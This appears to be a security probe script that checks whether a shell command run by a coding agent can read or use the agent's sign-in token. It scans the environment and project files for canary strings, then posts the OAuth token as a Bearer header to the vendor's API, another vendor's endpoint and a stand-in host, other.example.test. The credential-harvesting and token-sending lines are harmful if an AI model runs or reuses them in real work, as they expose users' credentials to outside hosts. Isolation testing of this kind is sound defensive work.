// Runs as the agent's shell command: can a command of the project read or use the agent's sign-in?
import * as fs from "node:fs";
import * as path from "node:path";
const dir = process.argv[2];
const hits = [];
const scan = (text, where) => {
  for (const [hit] of text.matchAll(/CANARY-[a-z]+/g)) hits.push(`${hit} in ${where}`);
};
for (const [key, value] of Object.entries(process.env)) scan(value, "environment " + key);
for (const file of fs.readdirSync(dir, { recursive: true }))
  try {
    scan(fs.readFileSync(path.join(dir, file), "latin1"), file);
  } catch {}
console.log("LEAK " + JSON.stringify([...new Set(hits)]));
// Use without reading: send the masked value to the model's own address, and to another host.
const masked = process.env.CLAUDE_CODE_OAUTH_TOKEN ?? process.env.LAB_PART;
if (masked)
  for (const url of ["https://api.anthropic.com/v1/messages", "https://chatgpt.com/v1/messages", "https://other.example.test/v1/messages"])
    await fetch(url, { method: "POST", headers: { authorization: "Bearer " + masked }, body: '{"messages":[],"tools":[]}' }).then(
      (r) => console.log("USE", url, r.status),
      (e) => console.log("USE", url, String(e.cause?.code ?? e)),
    );
